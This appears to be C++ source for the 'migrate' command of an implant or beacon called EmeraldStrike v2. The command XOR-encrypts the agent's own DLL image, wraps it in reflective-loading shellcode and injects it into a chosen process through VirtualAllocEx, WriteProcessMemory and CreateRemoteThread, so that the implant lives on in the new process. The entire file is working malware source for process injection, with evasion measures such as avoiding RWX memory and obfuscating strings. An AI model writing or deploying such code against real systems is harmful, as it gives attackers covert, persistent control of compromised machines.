// EmeraldStrike v2 — migrate command (src/commands/cmd_migrate.cc, P2 W3)
//
// Wire (frozen, mock MOCK_CMD_SCHEMAS["migrate"] mirrors the translator):
//   pid:int32
//
// Reads the agent's own mapped image from inst->Base (Buffer = the DllMain
// hDll, Length = OptionalHeader.SizeOfImage) and re-delivers it into a target
// process as the SAME blob shape the reflective shellcode artifact uses:
//
//   [ES_BOOTSTRAP_BYTES][16-byte descriptor LE][XOR-encrypted image]
//
// The descriptor is frozen (build/esbuild.py RDI_DESCRIPTOR_SIZE = 16):
//   u32 magic 0x53524449 ("IDRS" little-endian)
//   u32 dll_size            = inst->Base.Length (whole image)
//   u8  xor_key             = per-call random 1..255 (GetTickCount)
//   u8  version             = 1
//   u16 flags               = 0
//   4 reserved bytes        = 0 (PE starts at descriptor+16)
//
// The bootstrap at blob offset 0 runs on the remote thread entry: it maps the
// DLL with per-section permissions (zero RWX anywhere in the target) and
// calls DllMain, which re-checkins with the SAME embedded config uuid (the
// mock/server treats it as the same callback).
//
// Delivery: OpenProcess -> VirtualAllocEx(PAGE_READWRITE) ->
// WriteProcessMemory -> VirtualProtectEx(PAGE_EXECUTE_READ) ->
// CreateRemoteThread(blob_base). The blob page is RW then RX, never RWX.
//
// CFG caveat — DOCUMENTED, NOT FIXED (frozen decision, see P2 spec W3):
// CreateRemoteThread passes the blob address as the start routine, so on a
// CFG-enabled target the new thread fail-fasts with 0xC0000409 (GUARD_ICALL,
// proven live in P1b's CRT probe). migrate is a documented-plain primitive
// like shinject/CRT; the operator picks a non-CFG sacrificial process.
//
// On success the ORIGINAL beacon posts the response and sets inst->Running
// FALSE so its loop exits (the DLL stays mapped in the old process; the
// migrated instance in the target carries on).

#include "config.h"
#ifdef INCLUDE_CMD_MIGRATE

#include "commands.h"
#include "common.h"
#include "es_bootstrap.h"

// Blob descriptor constants (frozen contract, mirrors esbuild.assemble_rdi).
#define ES_MIGRATE_MAGIC    0x53524449u  // "IDRS" LE
#define ES_MIGRATE_VERSION  1
#define ES_MIGRATE_DESC_LEN  16

// No-CRT decimal append: dst gets the decimal digits of v, returns the
// advanced pointer (v1 cmd_inject pattern — no sprintf under -nostdlib).
static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

// Per-call random XOR key 1..255. GetTickCount is not in the frozen Win32
// table (src/core/main.cc is not touched for W3), so resolve it dynamically
// through the agent's own LoadLibraryA/GetProcAddress with stack strings.
// Falls back to GetCurrentProcessId when kernel32 resolution fails, and the
// key is forced nonzero (0 would store the image plaintext).
static DWORD _migrate_xor_key(PINSTANCE inst) {
    typedef DWORD (WINAPI *fnESGetTickCount)(VOID);
    fnESGetTickCount pGetTickCount = NULL;
    HMODULE hK32 = inst->Win32.LoadLibraryA(XSTR("kernel32.dll"));
    // HMODULE is not a HANDLE: no CloseHandle on the module handle (it is
    // already-mapped kernel32; the LoadLibraryA refcount bump is free).
    if (hK32) {
        pGetTickCount = (fnESGetTickCount)inst->Win32.GetProcAddress(
            hK32, XSTR("GetTickCount"));
    }
    DWORD key = 0;
    if (pGetTickCount) key = pGetTickCount();
    key ^= inst->Win32.GetCurrentProcessId();
    key &= 0xFF;
    if (key == 0) key = 1;
    return key;
}

// Step names for failure reporting (keeps .rdata clean of step strings).
static const char* _migrate_step_name(DWORD step) {
    switch (step) {
        case 1: return XSTR("OpenProcess");
        case 2: return XSTR("VirtualAllocEx");
        case 3: return XSTR("WriteProcessMemory");
        case 4: return XSTR("VirtualProtectEx");
        case 5: return XSTR("CreateRemoteThread");
        default: return XSTR("unknown");
    }
}

static VOID _migrate_fail(PINSTANCE inst, PPACKAGE response, DWORD step) {
    DWORD gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
    char errbuf[160] = {0};
    char* p = errbuf;
    _append_str(&p, "migrate failed at step ");
    p = _append_u32(p, step);
    _append_str(&p, " (");
    _append_str(&p, _migrate_step_name(step));
    _append_str(&p, "), GLE=");
    p = _append_u32(p, gle);
    package_add_string(inst, response, errbuf);
    response->is_error = TRUE;
}

VOID cmd_migrate(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: pid.
    DWORD pid = parser_int32(args);

    if (pid == 0) {
        package_add_string(inst, response, XSTR("Usage: migrate <pid>"));
        response->is_error = TRUE;
        return;
    }

    // Own image: inst->Base.Buffer = hDll mapped by the host loader,
    // inst->Base.Length = SizeOfImage (set in agent_init, src/core/main.cc).
    // (Used further below, after the descriptor key computation.)

    // Fresh descriptor + XOR-encrypted image copy on the local heap.
    // THE IMAGE MUST BE REBUILT IN FILE LAYOUT: inst->Base.Buffer points at
    // the VIRTUAL image (sections at their VAs), but the bootstrap's
    // section copy reads at FILE offsets (PointerToRawData). Shipping the
    // mapped bytes mangles the PE and kills the target process - proven
    // live (the migrated instance crashed the sleeper). Reconstruct:
    // headers as-is, then per section file[PointerToRawData] =
    // mapped[VirtualAddress], size = min(VirtualSize, SizeOfRawData).
    DWORD key = _migrate_xor_key(inst);

    // Parse the mapped image's PE headers (all readable in the first page).
    BYTE* image = (BYTE*)inst->Base.Buffer;
    if (!image || image[0] != 'M' || image[1] != 'Z') {
        package_add_string(inst, response, XSTR("migrate: own image is not a PE"));
        response->is_error = TRUE;
        return;
    }
    DWORD lfanew = *(DWORD*)(image + 0x3C);
    BYTE* nt = image + lfanew;
    WORD n_sections = *(WORD*)(nt + 6);
    DWORD size_of_headers = *(DWORD*)(nt + 0x54);
    // SizeOfOptionalHeader lives in the FILE HEADER at nt+0x14 (the first
    // attempt read nt+0x74 - inside the optional header, i.e. the export
    // directory size - so the section table pointer landed in the data
    // directories and the reconstruction copied sections to garbage raw
    // offsets; the migrant only ran because the header bytes themselves
    // were intact).
    BYTE* sec_tbl = nt + 0x18 + *(WORD*)(nt + 0x14);

    // File size = highest raw-data end.
    DWORD file_size = size_of_headers;
    for (WORD i = 0; i < n_sections; i++) {
        BYTE* s = sec_tbl + 40 * (DWORD)i;
        DWORD raw_ptr = *(DWORD*)(s + 20);
        DWORD raw_sz  = *(DWORD*)(s + 16);
        if (raw_ptr && raw_sz && raw_ptr + raw_sz > file_size)
            file_size = raw_ptr + raw_sz;
    }

    SIZE_T total = (SIZE_T)ES_BOOTSTRAP_SIZE + ES_MIGRATE_DESC_LEN + file_size;
    BYTE* blob = (BYTE*)es_malloc(inst, total);
    if (!blob) {
        package_add_string(inst, response, XSTR("migrate: blob allocation failed"));
        response->is_error = TRUE;
        return;
    }

    // Build the FILE-layout image at the blob's payload slot, then XOR.
    BYTE* desc = blob + ES_BOOTSTRAP_SIZE;
    BYTE* file_img = desc + ES_MIGRATE_DESC_LEN;
    es_memcpy(blob, (PVOID)ES_BOOTSTRAP_BYTES, ES_BOOTSTRAP_SIZE);
    es_memcpy(file_img, image, size_of_headers);
    for (WORD i = 0; i < n_sections; i++) {
        BYTE* s = sec_tbl + 40 * (DWORD)i;
        DWORD vsize = *(DWORD*)(s + 8);
        DWORD va    = *(DWORD*)(s + 12);
        DWORD rsz   = *(DWORD*)(s + 16);
        DWORD rawp  = *(DWORD*)(s + 20);
        if (!rawp || !va || !rsz) continue;
        DWORD n = vsize < rsz ? vsize : rsz;
        es_memcpy(file_img + rawp, image + va, n);
    }

    // [descriptor] little-endian fields, frozen layout (dll_size = FILE size)
    desc[0] = (BYTE)(ES_MIGRATE_MAGIC & 0xFF);
    desc[1] = (BYTE)((ES_MIGRATE_MAGIC >> 8) & 0xFF);
    desc[2] = (BYTE)((ES_MIGRATE_MAGIC >> 16) & 0xFF);
    desc[3] = (BYTE)((ES_MIGRATE_MAGIC >> 24) & 0xFF);
    desc[4] = (BYTE)(file_size & 0xFF);
    desc[5] = (BYTE)((file_size >> 8) & 0xFF);
    desc[6] = (BYTE)((file_size >> 16) & 0xFF);
    desc[7] = (BYTE)((file_size >> 24) & 0xFF);
    desc[8]  = (BYTE)key;
    desc[9]  = ES_MIGRATE_VERSION;
    desc[10] = 0; desc[11] = 0;             // flags u16 = 0
    desc[12] = 0; desc[13] = 0; desc[14] = 0; desc[15] = 0;  // reserved
    // [XOR-encrypted image, whole FILE image, key = descriptor xor_key]
    for (DWORD i = 0; i < file_size; i++) file_img[i] ^= (BYTE)key;

    // ── Remote delivery (zero RWX: RW write, RX execute) ──
    // All declarations up front: the fail path is a goto and C++ forbids
    // jumping over initialized locals (v1 discipline, -nostdlib builds).
    DWORD step = 1;
    HANDLE hProcess = NULL;
    HANDLE hThread = NULL;
    LPVOID remote = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;

    hProcess = inst->Win32.OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) goto fail;

    step = 2;
    remote = inst->Win32.VirtualAllocEx(
        hProcess, NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) goto fail;

    step = 3;
    if (!inst->Win32.WriteProcessMemory(hProcess, remote, blob,
                                        (SIZE_T)total, &written)) {
        goto fail;
    }

    step = 4;
    if (!inst->Win32.VirtualProtectEx(hProcess, remote, total,
                                      PAGE_EXECUTE_READ, &old_protect)) {
        goto fail;
    }

    step = 5;
    hThread = inst->Win32.CreateRemoteThread(
        hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) goto fail;

    // Success: the bootstrap maps the DLL in the target and DllMain
    // re-checkins with the same embedded config uuid.
    {
        char msg[96] = {0};
        char* p = msg;
        _append_str(&p, "Migrated to pid ");
        p = _append_u32(p, pid);
        _append_str(&p, " (image ");
        p = _append_u32(p, file_size);
        _append_str(&p, " bytes, xor key ");
        p = _append_u32(p, key);
        _append_str(&p, ")");
        package_add_string(inst, response, msg);
    }

    if (hThread) inst->Win32.CloseHandle(hThread);
    inst->Win32.CloseHandle(hProcess);
    es_free(inst, blob);

    // Original beacon stops its loop; the migrated instance carries on.
    inst->Running = FALSE;
    return;

fail:
    if (hProcess) inst->Win32.CloseHandle(hProcess);
    es_free(inst, blob);
    _migrate_fail(inst, response, step);
}

#endif // INCLUDE_CMD_MIGRATE